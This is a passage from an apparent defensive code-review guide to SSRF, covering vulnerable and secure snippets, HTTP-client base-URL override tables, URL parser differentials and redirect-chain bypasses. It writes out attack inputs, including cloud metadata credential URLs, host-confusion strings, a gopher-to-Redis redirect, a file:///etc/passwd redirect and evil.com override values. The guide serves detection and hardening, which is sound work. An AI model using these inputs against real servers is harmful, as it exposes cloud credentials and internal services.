- **SAFE**: Fixed base URL with only the path portion user-controlled, **and** the input is rejected if it parses as absolute or starts with `//` (or `\\`), **and** the resolved `origin` is re-checked against the intended base (a bare `startsWith("/")` path check is insufficient — `//evil.com` also starts with `/`)

### PHP
- **VULN**: `file_get_contents($_GET['url'])` — PHP wrappers support `file://`, `http://`, `php://`
- **VULN**: `curl_setopt($ch, CURLOPT_URL, $_POST['url'])`
- **VULN**: `$data = file_get_contents("http://" . $_GET['host'] . "/api")`
- **PARTIAL HARDENING (not a complete SSRF fix)**: `curl_setopt($ch, CURLOPT_PROTOCOLS, CURLPROTO_HTTPS)` — restricts scheme only; does not block SSRF to attacker-chosen HTTPS hosts (external targets, internal HTTPS services, some metadata endpoints). Host/IP allowlisting (and blocking link-local/private ranges after DNS resolution) is still required.

## Vulnerable vs Secure Examples (Ruby, Go, C#)

### Ruby — Net::HTTP / OpenURI

```ruby
# VULNERABLE: open() fetches arbitrary URL
def import
  url = params[:url]
  content = URI.open(url).read
end

# SECURE: restrict scheme and host before open
def import
  url = params[:url]
  uri = URI.parse(url)
  raise "Forbidden" unless uri.is_a?(URI::HTTPS) && uri.host == "data.example.com"
  content = uri.open.read
end
```

### Go — net/http

```go
// VULNERABLE: user-supplied URL passed to http.Get
func proxyHandler(w http.ResponseWriter, r *http.Request) {
    target := r.URL.Query().Get("url")
    resp, _ := http.Get(target)
    io.Copy(w, resp.Body)
}

// SECURE: allowlist host after parse
func proxyHandler(w http.ResponseWriter, r *http.Request) {
    target := r.URL.Query().Get("url")
    u, err := url.Parse(target)
    if err != nil || u.Hostname() != "api.example.com" {
        http.Error(w, "Forbidden", 403)
        return
    }
    resp, _ := http.Get(target)
    io.Copy(w, resp.Body)
}
```

### C# — HttpClient

```csharp
// VULNERABLE: user-supplied URL passed to HttpClient
[HttpGet("proxy")]
public async Task<IActionResult> Proxy([FromQuery] string url)
{
    var response = await _httpClient.GetAsync(url);
    return Content(await response.Content.ReadAsStringAsync());
}

// SECURE: allowlist host before request
[HttpGet("proxy")]
public async Task<IActionResult> Proxy([FromQuery] string url)
{
    if (!Uri.TryCreate(url, UriKind.Absolute, out var uri) ||
        uri.Host != "api.example.com")
        return Forbid();
    var response = await _httpClient.GetAsync(url);
    return Content(await response.Content.ReadAsStringAsync());
}
```

## Cloud Metadata Endpoint Exposure

```java
// VULNERABLE: fetching user-controlled URL that can reach cloud metadata
// AWS IMDSv1: http://169.254.169.254/latest/meta-data/iam/security-credentials/
// GCP: http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/
// Azure: http://169.254.169.254/metadata/instance?api-version=2021-02-01
// These endpoints return cloud credentials when hit from the server

// VULN indicator: any URL fetch with user-controlled host/path that is NOT blocked
// by allowlist — cloud metadata IPs must be explicitly blocked
String url = request.getParameter("url");
restTemplate.getForObject(url, String.class);  // no IP allowlist check
```

### What to flag: Any HTTP client call with user-controlled URL where there is NO:
- IP blocklist that includes `169.254.169.254`, `metadata.google.internal`, `169.254.170.2`
- Scheme allowlist restricting to `https://` only on specific domains
- Host/IP validation against an allowlist

## Base-Relative URL Resolution Override (absolute / protocol-relative first arg discards the base)

A very common "safe-looking" pattern resolves user input **against a fixed base** intending the input to be only a *path* appended to a trusted origin (`new URL(userPath, "http://localhost:3000")`). Per the WHATWG URL spec (and the equivalent rule in every major language's resolver), **if the first argument is already an absolute URL, the base is silently discarded** — and a **protocol-relative** value (`//evil.com/x`) overrides the host while keeping the base's scheme. So `userPath = "https://evil.com"` or `"//evil.com"` makes the "localhost" fetch go to `evil.com` (SSRF), and the same primitive is an open-redirect when the resolved URL is sent in a `Location` header. This is **not** a parser differential — a single parser produces the attacker origin; the bug is trusting base-relative resolution without forcing the input to be relative.

```javascript
// VULN: base is discarded when userPath parses as absolute / protocol-relative
const target = new URL(userPath, "http://localhost:3000");
// userPath="https://evil.com"  -> https://evil.com/   (full override)
// userPath="//evil.com/x"      -> http://evil.com/x   (protocol-relative override)
http.get(target.href, ...);

// SAFE: reject anything that parses as absolute, then resolve as a pure path,
// and re-check the resolved origin against the intended one.
if (/^[a-z][a-z0-9+.-]*:/i.test(userPath) || userPath.startsWith("//")) {
  throw new Error("absolute/protocol-relative path not allowed");
}
const base = new URL("http://localhost:3000");
const target = new URL(userPath.replace(/^\/+/, "/"), base);
if (target.origin !== base.origin) throw new Error("origin escaped");
```

Equivalent base-discard resolvers to flag across languages (same "absolute first arg wins" rule): Python `urllib.parse.urljoin(base, userInput)`; Java `new URL(URL base, String spec)` / `URI.resolve`; Go `base.ResolveReference(ref)` / `base.Parse(ref)`; .NET `new Uri(Uri base, string relative)`; Ruby `URI.join`. **SAST signal**: any base+relative join where the relative component is user-controlled and is not first validated to be a path (no scheme, not starting with `//`, optionally not containing `\`), *and* the resolved `origin`/`host` is not re-compared to the intended base before the outbound fetch / redirect. A path-only allowlist or `startsWith("/")` check is insufficient because `//evil.com` also starts with `/`.

**Custom path→URL resolvers / path overrides in HTTP-client base classes.** Any SDK/REST-client base class that exposes a path-based API (`this.get(path)`, `this.post(path, …)`, `this.put`, `this.delete`) and resolves `path` against a configured `baseURL` is in scope — typically via a single resolver method (an overridable hook or a private helper) that ends in `new URL(normalizedPath, base)` / a join. The canonical instance is **Apollo `RESTDataSource`'s overridable `resolveURL(path, request)`**, but the pattern is generic: a `baseURL`-bound client with a per-request `path`. When `path` is user-influenced (a route/query param, a GraphQL arg, an ID, or anything flowing in cross-module), an **absolute** (`https://evil.com`) value rebases off the trusted `baseURL` and the framework then fetches it → SSRF, even though the caller "only passes a path." A hand-rolled normalizer that **strips a single leading slash is NOT a fix**: `path.startsWith('/') ? path.slice(1) : path` leaves `https://evil.com` untouched (absolute override) and turns `///evil.com` into `//evil.com` (**protocol-relative** override → `http://evil.com/`). Treat any custom path→URL resolver / path-join in an HTTP-client class as an SSRF sink unless it rejects absolute + `//`/`\\`-leading inputs **and** re-checks the resolved `origin` against `baseURL`.

```typescript
// Generic shape: a base-bound client resolves a per-request path into the upstream URL.
// (Apollo RESTDataSource is one instance — override resolveURL(path, request); the same applies
//  to any hand-rolled `resolveUrl`/`buildUrl`/`join(base, path)` helper in an HTTP-client class.)

// VULN: single-slash strip, then base-relative resolve.
// client.get(userPath) with userPath="https://evil.com" or "///evil.com" leaves the trusted baseURL.
function resolveUpstreamUrl(path: string, baseURL: string): URL {
  const base = baseURL.endsWith('/') ? baseURL : `${baseURL}/`;
  const normalizedPath = path.startsWith('/') ? path.slice(1) : path;  // insufficient
  return new URL(normalizedPath, base);
}

// SAFE: reject absolute/protocol-relative/backslash, resolve, then pin to baseURL origin.
function resolveUpstreamUrl(path: string, baseURL: string): URL {
  if (/^[a-z][a-z0-9+.-]*:/i.test(path) || /^[/\\]{2}/.test(path) || path.includes('\\')) {
    throw new Error('invalid path');
  }
  const base = new URL(baseURL.endsWith('/') ? baseURL : `${baseURL}/`);
  const url = new URL(path.replace(/^\/+/, ''), base);
  if (url.origin !== base.origin) throw new Error('path escaped base origin');
  if (!url.pathname.startsWith(base.pathname)) throw new Error('path escaped base prefix');
  return url;
}
```

**Pinning the origin is not enough — pin the base *path prefix* too.** Absolute and protocol-relative
inputs are the loud variant; the common one in practice is a **relative segment (`../`) that keeps the
origin and escapes the base path**. `new URL('../../admin/x', 'https://upstream.internal/v1/')` resolves to
`https://upstream.internal/admin/x`: same origin, so an origin-only guard passes it. The upstream service is
usually an internal API whose path prefix *is* its authorization boundary, so escaping `/v1/` reaches a
privileged tier (`/admin/...`, `/internal/reconfigure`) or another principal's resources
(`../{victimId}/{resourceId}`) on a host the caller could never address directly. File it as SSRF when the
resolved URL is fetched, and additionally as IDOR/BFLA when the escaped path lands on another user's object.

The guard is a **prefix comparison on the resolved `pathname`**, done after resolution — not a
`includes('..')` blocklist on the input, which misses encoded and mixed forms. Note `new URL` does *not*
decode `%2f`, so `..%2f..%2fadmin` stays inside the base prefix at the resolver and can still traverse if
the **upstream** server decodes it: reject percent-encoded separators in path segments as well. A tainted
segment in **any** position is in scope for this variant — unlike host escape, `../` does not need
first-segment placement.

**Do NOT dismiss SSRF just because "no user-controlled *full URL* is passed to an HTTP client."** That heuristic is wrong for base-rebasing: a user-controlled **path/path-segment** resolved against a base and then fetched is sufficient for CWE-918. The same `new URL(path, base)` / `resolveURL` / `urljoin` sink is frequently filed **only** as path traversal (CWE-22) — it must be **re-judged for SSRF (CWE-918) on the same sink** whenever the resolved URL reaches an outbound HTTP client (cross-ref `path_traversal_lfi_rfi.md`). Reachability is often non-obvious: the tainted segment may need **first-segment placement** (it must land as the host/scheme-bearing part of the resolved URL, not a later path segment) and may arrive through a **cross-module taint chain** (e.g. a privileged resolver passing an attacker-influenced value into a shared data-source method) — trace these rather than stopping at "looks like a path."

### Configured-base HTTP clients (the `baseURL`/`prefixUrl`/`BaseAddress` footgun)

Apollo `RESTDataSource` is **not** special — almost every mainstream HTTP client that supports a configured base URL applies the same WHATWG/RFC-3986 rule: **a per-request `url`/`path` that is itself absolute (or, for spec-based resolvers, protocol-relative) overrides the base and is fetched as-is.** So `client.get(userInput)` is an SSRF sink whenever `userInput` is attacker-influenced, even though the developer "only configured a trusted base." This is a real, shipped vulnerability class — e.g. **axios CVE-2025-27152** (CWE-918): an absolute URL passed to a `baseURL`-configured instance is sent to the attacker host *and leaks the configured auth headers / API keys* to it.

| Client (lang) | Base config | Override behavior when per-request arg is absolute / `//` | Safe knob |
|---|---|---|---|
| **axios** (JS/TS) | `axios.create({ baseURL })` | Absolute **and** protocol-relative arg overrides base → request + headers sent to attacker host (CVE-2025-27152, ≤1.8.1) | `allowAbsoluteUrls: false` (≥1.8.2) **plus** re-check host; don't pass user input as `url` |
| **fetch / undici / node-fetch** (JS) | `new URL(path, base)` then `fetch` | Absolute or `//host` discards base (WHATWG) | reject absolute/`//`, re-check `origin` |
| **got** (JS) | `prefixUrl` | Safer: **throws** if `input` starts with `/`; `prefixUrl` is concat, not resolution — but a `URL`/`Request` instance argument bypasses `prefixUrl` | keep input a string suffix; never build the arg from a user `URL` object |
| **ky** (JS) | `prefixUrl` | Safer (same model as got); still applies to absolute strings and a `URL`/`Request` arg bypasses it | same as got |
| **httpx** (Python) | `Client(base_url=…)` | `_merge_url` only prepends base when arg `is_relative_url` (no scheme **and** no host); an absolute or `//host` arg (has host) is used as-is | validate arg is relative; re-check resolved host |
| **requests** (Python) | `urljoin(base, path)` / `BaseUrlSession` | `urljoin` absolute/`//` arg overrides base | reject absolute/`//`, re-check host |
| **Spring `WebClient`/`RestTemplate`** (Java) | `baseUrl(…)` / `DefaultUriBuilderFactory` | absolute `uri(userInput)` overrides base | build with fixed host + `UriComponentsBuilder` path-only; allowlist host |
| **Retrofit** (Java/Kotlin) | `baseUrl(…)` + `@Url` param | `@Url` absolute **or** `//host` **or** `/abs-path` overrides/ rebases base ("it's how URLs work") | never bind user input to `@Url`; use `@Path` (encoded) on a fixed route |
| **OkHttp** (Java/Kotlin) | `baseUrl.resolve(link)` | absolute/`//` link discards base origin | reject, then compare `resolvedUrl.host` |
| **resty** (Go) | `client.SetBaseURL(…)` | absolute arg to `R().Get(url)` overrides base | reject absolute/`//`, re-check host |
| **.NET `HttpClient`** | `BaseAddress` | absolute request URI ignores `BaseAddress`; a `/leading` relative URI also discards the base **path** (same-host → traversal, not SSRF) | pass a `new Uri(base, relativeNoLeadingSlash)` you built; allowlist host |
| **Faraday** (Ruby) | `Faraday.new(url: base)` | absolute arg to `conn.get(arg)` overrides base | reject absolute/`//`, re-check host |
| **Guzzle** (PHP) | `new Client(['base_uri' => …])` | RFC-3986 §5.2 merge: an **absolute** request URI (has scheme+host) is used **as-is, base ignored**; a `//host` replaces scheme+authority; a leading-`/path` replaces the base path — so a user-controlled `$client->get($uri)`/`request($m,$uri)` argument rebases off `base_uri` | keep the URI a relative suffix (no leading `/`); reject absolute/`//`; re-check host; don't forward configured `headers`/`auth` to a non-allowlisted host |
| **aiohttp** (Python) | `ClientSession(base_url=…)` | since **3.12** an **absolute** request URL (scheme+host) overrides `base_url` (yarl RFC-3986 join); the "trusted base" gives false safety | validate arg is relative (no scheme/host); re-check resolved host; never pass a user URL to `session.get/request` |
| **Spring `RestClient`** (Java 6.1+) | `RestClient.builder().baseUrl(…)` | shares `DefaultUriBuilderFactory` with `WebClient`/`RestTemplate`: an **absolute** `.uri(userInput)` **ignores the base** — the modern client, same footgun | fixed relative `uri()` template + encoded vars; allowlist host (same as the WebClient/RestTemplate row) |
| **ofetch / `$fetch`** (JS/TS — Nuxt default) | `ofetch.create({ baseURL })` | resolves via ufo `withBase()`, which returns the request URL **unchanged when it already has a protocol** (absolute) — so an absolute request URL discards `baseURL` (same class as raw `fetch`) | reject absolute inputs; keep the request a relative path; re-check `origin`; don't pass user input as the request URL |
| **HTTParty** (Ruby) | `base_uri "https://…"` | `base_uri` is prepended **only to relative paths**; an **absolute** URL passed to `HTTParty.get/post(arg)` (or `.get(arg)` on an including class) is fetched as-is → base ignored | reject absolute/`//`; keep the arg a relative path; re-check host |
| **Laravel `Http`** (PHP) | `Http::baseUrl('https://…')` | Guzzle-backed: `baseUrl` is prepended **only when the request URL does not start with `http://`/`https://`**, so an **absolute** URL to `->get($url)`/`->post($url)` is used as-is → base ignored | keep the URL a relative path; reject `http(s)://`-prefixed input; re-check host; don't forward `withToken`/`withHeaders` creds to a non-allowlisted host |
| **Ktor client** (Kotlin, multiplatform) | `defaultRequest { url(base) }` | a **full URL** in the request (`client.get("https://evil")`, or per-request `url { takeFrom(userInput) }`) overrides the default base; a leading-`/` request path also replaces the base path (RFC-3986) | fixed relative request path; reject absolute/`/`-leading input; re-check host |
| **Ktorfit** (Kotlin/KMP, Ktor-based) | `Ktorfit.Builder().baseUrl(…)` + `@GET`/`@Url` | Retrofit-style KSP client: the annotation path is appended to `baseUrl`, but a value (or a `@Url` function arg) that **starts with `http`/`https` is used instead of `baseUrl`** — a user-controlled `@Url` discards the base (same footgun as Retrofit `@Url`) | keep the `@Url`/path a relative literal; reject absolute/`//`-leading values; re-check host |
| **Dio** (Dart/Flutter) | `Dio(BaseOptions(baseUrl: …))` | the dominant Flutter client: when the request path is itself a complete URL (starts with `http(s)://`), `baseUrl` is **ignored** and the absolute URL is fetched | keep `dio.get(path)` a relative path; reject `http(s)://`-prefixed input; re-check host |
| **chopper** (Dart/Flutter) | `ChopperClient(baseUrl: …)` + `@Get(path:)` | Retrofit-style codegen client: if the `path` (or a dynamic `@Path`) is a full URL, the client **and** service `baseUrl` are **ignored** and the absolute URL is used | keep `path` a relative literal; reject `http(s)://`-prefixed/`//` values; re-check host |
| **Unirest** (Java/Kotlin) | `config().defaultBaseUrl(…)` | per docs the default base "is overridden if the URL contains a valid base already" — `Unirest.get("http://evil")` ignores `defaultBaseUrl` | keep the arg a relative path; reject absolute; re-check host |
| **Fuel** (Kotlin/Android) | `FuelManager.instance.basePath` | `basePath` is prepended **only to relative path strings**; a request string that is already a full URL (`"https://evil".httpGet()`) is used as-is → base ignored | keep the path relative; reject full-URL strings; re-check host |
| **Tesla** (Elixir) | `plug Tesla.Middleware.BaseUrl, "…"` | the default (`:insecure`) policy does **not** prepend the base to a **fully-qualified** request URL (with scheme) — the absolute URL overrides the base; `Req.new(base_url: …)` behaves the same via `URI.merge` (absolute request URL wins) | for user-controlled URLs set the middleware's **`:strict`** policy; reject absolute/`//`; re-check host |
| **req** (Go — imroc/req) | `client.SetBaseURL(…)` | an **absolute** URL to `R().Get(url)`/`R().Post(url)` overrides the base (same model as resty) | reject absolute/`//`; re-check host |
| **apisauce** (JS/TS — React Native) | `create({ baseURL })` | thin **axios** wrapper → inherits axios's absolute-arg override; `api.get(userUrl)` with an absolute URL rebases off `baseURL` and can leak configured headers | same as axios: `allowAbsoluteUrls:false` + re-check host; don't pass user input as the url |
| **`request` / `request-promise`** (Node — legacy, deprecated but still very widespread) | `request({ baseUrl, uri })` / `request.defaults({ baseUrl })` | resolves `uri` against `baseUrl` via Node `url.resolve()`, so an **absolute** `uri` (or `//host`) overrides `baseUrl` — a user-influenced `uri` is fetched as-is | reject absolute/`//` `uri`; keep it a relative path; re-check host |
| **Vert.x `WebClient`** (Java) | `WebClientOptions`/`setDefaultHost` (optional) | the **`*Abs` method family** — `getAbs`/`postAbs`/`putAbs`/`deleteAbs`/`headAbs`/`requestAbs(method, absoluteUri)` — takes a **full absolute URI** and ignores any default host; user-controlled arg → SSRF | use the split form `client.get(port, host, uri)` with a fixed host + relative `uri`; if a full URL is unavoidable, allowlist-check its host before `*Abs` |
| **Spring `RestTemplate` (RestTemplateBuilder)** (Java) | `rootUri(…)` / `baseUri(…)` | the root is applied **only to `String` URLs that start with `/`**; an **absolute** URL string, or any `java.net.URI`-typed method variant, ignores the root and is fetched as-is | keep request URLs relative literals beginning `/`; reject absolute/`//`-leading strings and re-check host before the call |
| **Reactor Netty `HttpClient`** (Java) | `HttpClient.create().baseUrl(…)` | `.uri(String)` starting with `/` gets `baseUrl` prepended, but an **absolute** `.uri(...)` (or the `.uri(URI)` overload) overrides `baseUrl` entirely — Spring `WebClient` sits on this client | pass only relative `/`-paths; reject absolute/`//` values; if a full URL is required, allowlist-check its host first |

**Generic SAST signal (any row):** a client is instantiated with a hardcoded base URL/prefix, and a **later `.get/.post/.put/.delete/.request`/`@Url`/`uri()` call passes a non-literal (user-influenced) path/url** that is not first validated to be relative (no scheme, not `//`-leading, optionally no `\`) **and** whose resolved host/origin is not re-compared to the configured base before the request. Treat the `baseURL`-configured-but-absolute-arg-allowed shape as VULN by default — the configured base provides a false sense of safety and, like axios, often carries credentials that then leak to the attacker host.

**App-level base via HTTP interceptor (Angular `HttpClient` and similar).** Some very-high-usage clients have **no** built-in base option, so teams add one with an interceptor — most commonly `intercept(req){ return next.handle(req.url.startsWith('http') ? req : req.clone({ url: base + req.url })) }`. That conditional **passes an absolute request URL straight through unchanged**, so a user-influenced absolute URL handed to `HttpClient.get(url)` is fetched as-is (same footgun as raw `fetch`, just relocated into the interceptor). **SAST signal**: a base-prepending HTTP interceptor whose prepend is gated on `!startsWith('http')`/`isRelative`, plus any `http.get/post(userUrl)` where the URL is user-influenced. **SAFE**: in the interceptor, reject absolute/`//`-leading request URLs (don't just skip prepending) and re-check host; keep request URLs relative literals.

### Declarative / SDK-style REST-client libraries (the `RESTDataSource` footgun in every language)

The same footgun appears one layer up, in **"API client" / "data source" / "integration SDK" abstractions** where you subclass or annotate a client with a configured base URL and call relative-path methods. These hide the sink behind a decorator/annotation/base-class method (not a visible `fetch(`), so grep-for-HTTP-client misses them — yet an **absolute / protocol-relative / base-overriding argument** still escapes the configured base (often forwarding the configured auth headers to the attacker host). Flag when the per-call path/url/`URI`/endpoint argument is user-influenced and not validated as relative + host-rechecked.

| Library (lang) | Base config | Per-request override sink to flag |
|---|---|---|
| **Apollo `RESTDataSource` / `@apollo/datasource-rest`** (JS/TS) | `this.baseURL` / `resolveURL()` | `this.get(path)` with absolute/`//` `path`, or an overridden `resolveURL` (see section below) |
| **OpenFeign / Spring Cloud OpenFeign** (Java) | `@FeignClient(url=…)` / `Feign.target(…)` | a **`java.net.URI` method parameter (any position) replaces the base URL** — documented "expected behavior," routinely flagged as SSRF |
| **Spring 6 HTTP Interface** (Java) | `@HttpExchange` + base `RestClient`/`WebClient` | a `URI` argument to the exchange method overrides the configured base |
| **MicroProfile Rest Client** (Java/Jakarta) | `@RegisterRestClient(baseUri=…)` | per-call `URI`/`@Path`-built absolute target overriding `baseUri` |
| **Refit** (.NET) | `RestService.For<T>(baseUrl)` | per-request **full URL** via `[Get("{url}")]` interpolation or an absolute `HttpRequestMessage.RequestUri` |
| **RestSharp** (.NET) | `new RestClient(baseUrl)` | docs: "when base URL is set you can use both relative **and absolute** path" → an absolute `RestRequest`/`GetJsonAsync("http://…")` resource overrides `BaseUrl` |
| **Flurl** (.NET) | `"base".AppendPathSegment(x)` | `x` absolute (or a user-built full URL) → request goes to attacker host |
| **Saloon** (PHP) | Connector `resolveBaseUrl()` + Request `resolveEndpoint()` | an absolute `resolveEndpoint()` value overrides the connector base |
| **Symfony HttpClient** (PHP) | `ScopingHttpClient` / `base_uri` option | absolute URL arg ignores the scoped `base_uri` |
| **Sling** (Go) | `sling.New().Base(base)` | `.Path(p)` uses `url.ResolveReference` → absolute/`//` `p` rebases to attacker host |
| **Her** (Ruby) | `Her::API.setup url:` (Faraday-backed) | full-path request methods — `Model.get/post/put("<path>")`, `get_collection`/`get_resource`, `request(_path: …)` — pass the path to Faraday, so an **absolute** path arg overrides the base (inherits the Faraday row above) |
| **OpenAPI-generated clients** (all langs) | config `BasePath`/`servers[]` / `Configuration.host` | operation methods that accept a server-override or full-URL param; a settable `servers`/`host` from user input |
| **Uplink / Slumber / Tapioca** (Python) | Retrofit-style `base_url` | a dynamic/`@get`-templated URL or `Url`-typed arg that carries an absolute value |
| **Micronaut declarative `@Client`** (Java/Kotlin) | `@Client("http://base")` / `@Client(id=…)` | a **`@Get`/`@Post` template value or a `URI`/`String`/`@PathVariable` argument that carries an absolute (or `//host`) value** rebases off the configured base (Feign/Retrofit-analog); also the low-level `HttpClient.retrieve()`/`exchange()` with `HttpRequest.GET(userUrl)` |
| **openapi-fetch / openapi-typescript** (JS/TS) | `createClient({ baseUrl })` | `client.GET("/path", …)` composes the URL via the WHATWG `new URL(path, baseUrl)` rule, so an **absolute or `//host` path** discards `baseUrl` (same footgun as `fetch`); typed-path safety does not validate the *value* |
| **wretch** (JS/TS) | `wretch(base)` / `.url(path)` | `.url(x, replace?)` — a `//host`/absolute `x`, or `.url(x, true)` (replace mode) with a full URL, rebases off the base then `fetch`es |
| **graphql-request** (JS/TS) | `new GraphQLClient(endpoint)` | the `endpoint` (or a per-request `{ url }`) built from user input is fetched server-side → SSRF; a GraphQL-specific instance of the base/URL footgun |
| **@nestjs/axios `HttpService`** (TS — NestJS) | `HttpModule.register({ baseURL })` / `axiosRef` | a **thin axios wrapper**: `this.http.get(userUrl)` inherits axios's absolute-arg override (an absolute/`//host` URL discards `baseURL` and leaks the configured headers) — the most common HTTP client in NestJS/TS backends; treat exactly like the axios row (`allowAbsoluteUrls:false` + host re-check) |
| **generated TS clients — `OpenAPI.BASE` (openapi-typescript-codegen) / `client.setConfig({ baseUrl })` (@hey-api/openapi-ts) / `oazapfts` `defaults.baseUrl`** (TS) | a **process-global, runtime-mutable base** | setting the global base from request input rebases every in-flight call to the attacker host (SSRF) **and** races/leaks across concurrent requests (cross-ref `shared_client_cache_leak.md`); an absolute value in an operation's path param also overrides. Pin the base at build/deploy time; never assign `OpenAPI.BASE`/`setConfig({baseUrl})` from user input at request time |
| **ts-rest `@ts-rest/core`** (TS) | `initClient(contract, { baseUrl })` | builds the URL as `` `${baseUrl}/${path}` `` — SSRF when **`baseUrl` is user-derived** (multi-tenant/config), when a **path/param lands in the host position** of the template, or when a custom `api`/`tsRestFetchApi` fetcher resolves the value with `new URL`; keep `baseUrl` server-fixed and params in later path segments (URL-encoded) |
| **Zodios `@zodios/core`** (TS) | `new Zodios(baseURL, api)` | **axios-backed** typed client → inherits axios's absolute-arg override on a per-call `url`/path parameter (and the `allowAbsoluteUrls` fix); same guidance as axios |

**Same SAFE rule for all:** never bind user input to the base-overriding argument (`URI` param, `@Url`, full-URL endpoint, absolute resource); keep the route a fixed relative template with encoded `@Path`/segment params; if a dynamic target is unavoidable, reject inputs that parse as absolute or start with `//`/`\` and re-compare the resolved host against an allowlist before the call; never forward configured credentials to a non-allowlisted host.

**Not this class — host-pinned clients (don't false-positive):** some "REST ORM" libraries pin the request to the configured base host, so a user-controlled **path/id** stays on that host and is *not* a base-override SSRF. **Rails `ActiveResource`** is the canonical example: its `Connection` opens `Net::HTTP` to `self.site`'s host and sends the (escaped) `id`/path/`:from` as the request-target **to that pinned host** — `Model.find(id)` / `find(:all, from: "/path")` do not cross origins. For `ActiveResource`, SSRF only arises when **`self.site`/`self.prefix` is itself built from user input** (configurable/multi-tenant endpoint) — judge that under the generic *configured base set from user input* rule, not the absolute-arg-override shape above. The same **don't-false-positive** guidance applies to high-usage mobile clients that have no base-override footgun: **Moya** (Swift/iOS) builds each request as `TargetType.baseURL` + `path` via `appendingPathComponent`, which **cannot cross to another host** (host-pinned; SSRF only if `baseURL` itself is user-derived); **Alamofire** and **`URLSession`** (Swift) and the standard Dart **`package:http`** have **no base-URL concept at all** (callers pass a full `URL`/`Uri`), so they are ordinary full-URL sinks — flag them only when that full URL is user-controlled, not as a base-override.

## SSRF via URL Parser Differentials

```java
// VULNERABLE: validation checks parsed URL but request uses raw input
// Parser differential: java.net.URL vs Apache HttpClient may parse differently
String url = request.getParameter("url");
URL parsed = new URL(url);
// Allowlist check on parsed.getHost() — but HTTP client may follow redirect
// to internal target after passing host check

// VULNERABLE: URL with credentials bypasses host-based allowlist
// http://allowed.com@169.254.169.254/ — some parsers use the part after @ as host
// http://169.254.169.254#allowed.com — fragment ignored by some validators
```

### WHATWG vs RFC3986 — Backslash and Userinfo Split

Some HTTP clients (WHATWG URL algorithm) treat `\` as `/` and normalize `http://allowed\@attacker/` differently from RFC3986 parsers used in validators:

```text
http://allowed.com\@169.254.169.254/latest/meta-data/
http://allowed.com\169.254.169.254/
```

**VULN condition**: allowlist/blocklist runs on `java.net.URL`, `urlparse`, or regex over raw string; outbound `fetch`/`HttpClient`/`requests` uses a different parser — host seen by validator ≠ host connected.

**Grep seeds**: dual parse paths (`new URL` + `HttpClient`), `normalize.*url` after allowlist check, `allowedHosts.includes(host)` on pre-decode string.

**SAFE**: single canonical parser library for validate and fetch; compare normalized punycode host; connect to pinned resolved IP; reject URLs containing `\`, unescaped `@` in authority, or userinfo components unless explicitly required.

### Normalize-Before-Allowlist (Recollapse)

**VULN condition**: security check on raw or once-decoded input; HTTP client applies additional decoding, Unicode normalization, or scheme-default port folding before connect:

```python
# VULN: check raw, fetch after client normalizes
if '169.254.' not in user_url:  # bypass via percent-encoding, IDNA, fullwidth chars
    requests.get(user_url)
```

**SAFE**: `urllib.parse` / WHATWG parse → IDNA encode hostname → resolve → IP range check → pin IP → fetch with redirect re-validation at each hop.

### Metadata Path / Fragment Tricks

```text
http://169.254.169.254/latest/meta-data/#@allowed.com
http://metadata.google.internal/#@cdn.example.com
```

Validators that strip fragments or compare only the pre-`#` portion may approve a metadata URL while error messages/logging show the allowlisted fragment host. Fetch clients ignore fragment for HTTP — full request hits metadata.

**SAFE**: parse with one library; validate `hostname` from authority only (never fragment); block link-local/metadata IPs after DNS resolution regardless of fragment/userinfo.

## SSRF via Redirect Chain (30x Bypass)

The single most common way to defeat an SSRF allowlist: the attacker controls (or owns) an **allowlisted** host that answers with a redirect (`Location:`) to an internal target. The validator approves the *initial* URL; the HTTP client then **auto-follows** the redirect and connects to the host the validator never saw. Treat any user-controlled fetch that follows redirects without **re-validating every hop** as Likely Vulnerable.

**Status-code breadth** — do not reason about `301`/`302` only. Common clients follow the whole 3xx family — `300, 301, 302, 303, 305, 307, 308` — and permissive clients/`libcurl` follow **non-standard 3xx codes** (e.g. `332`, any `3xx` with a `Location`). A filter or mock that special-cases 301/302 misses the rest.

**307 / 308 preserve method and body** — unlike 301/302/303 (which may downgrade to GET), `307`/`308` replay the **original verb and body** to the redirect target — needed to reach verb-sensitive internal services (POST-only RPC, IMDSv2 `PUT`, Redis/`gopher` payloads carried in a POST body).

**Scheme switch on redirect (high value)** — scheme allowlists enforced only on the *initial* URL are bypassed when `Location:` switches scheme:
```text
GET https://allowed.com/avatar.jpg   ->   302 Location: gopher://127.0.0.1:6379/_<redis-payload>
                                            (or file:///etc/passwd, dict://127.0.0.1:6379/INFO)
```
If the client follows cross-scheme redirects, a read-only HTTP fetcher becomes a `gopher`/`file`/`dict` primitive. Cross-ref "Scheme Allowlist / Protocol Smuggling" and `rce.md`.

**Redirect to internal / alternate-encoded host** — `Location:` to `169.254.169.254`, any alternate IP encoding, `instance-data`, `metadata.google.internal`, or a rebinding host. The first-hop allowlist/IP check never runs on the redirect target. Cross-ref the IP-encoding canonicalization matrix.

**Fake-extension / content-type / response-shape bypass** — "image/JSON/CSV/XML/PDF only" proxies that validate the **request URL extension** or the **first response's `Content-Type`** are bypassed because the allowlisted `…/thumb.jpg` (right extension) responds `30x` to metadata. The redirect response can also carry a **spoofed `Content-Type`** and a valid-looking **body** (or no body), defeating checks that "the response looks like a real JPEG/JSON". The extension/content-type proves nothing about the *final* host.

**`Location` honored on non-3xx** — some clients follow `Location` on `201 Created` and `Content-Location` on `200 OK`. A validator that only inspects 3xx responses misses these.

**Non-HTTP protocol redirects** — redirect-following is not HTTP-only: an `RTSP 301`/`Location` (and other line-oriented protocols) likewise sends the client to an internal target. Flag redirect-follow on any protocol client whose target derives from user input.

**Protective agent dropped on a cross-scheme redirect (Node.js)** — an SSRF guard implemented as a custom `http.Agent` (DNS-pinning / private-IP-blocking / `lookup` hook) is **protocol-keyed**: `axios`/`node-fetch`/`got`/`http(s).request` apply `httpsAgent` only to `https:` and `httpAgent` only to `http:` (a bare `agent` covers just one scheme). A validated `https://` target that **redirects to `http://`** (or vice-versa) is then fetched with the **default** agent, so the guard silently does not run on the redirect hop → SSRF; the sharpest instance is a redirect helper that **explicitly drops the agent on a protocol switch** — the `request` library's `lib/redirect.js` does `if (uri.protocol !== prev.protocol) delete request.agent`, so a filtering agent from `ssrf-req-filter`-style libraries is removed the moment the attacker's allowlisted host 302s across schemes to `http://localhost/…` (CVE-class). Per-client behavior differs: `request` drops the agent by design; `axios` is exposed when only one of `httpAgent`/`httpsAgent` is set; `node-fetch` **fails safe for this variant by refusing cross-protocol redirects** (the agent-model gap still bites the others). Same root cause when any wrapper recreates the request on redirect without re-attaching the guard. **SAST signal**: a custom SSRF-protection agent bound to only one of 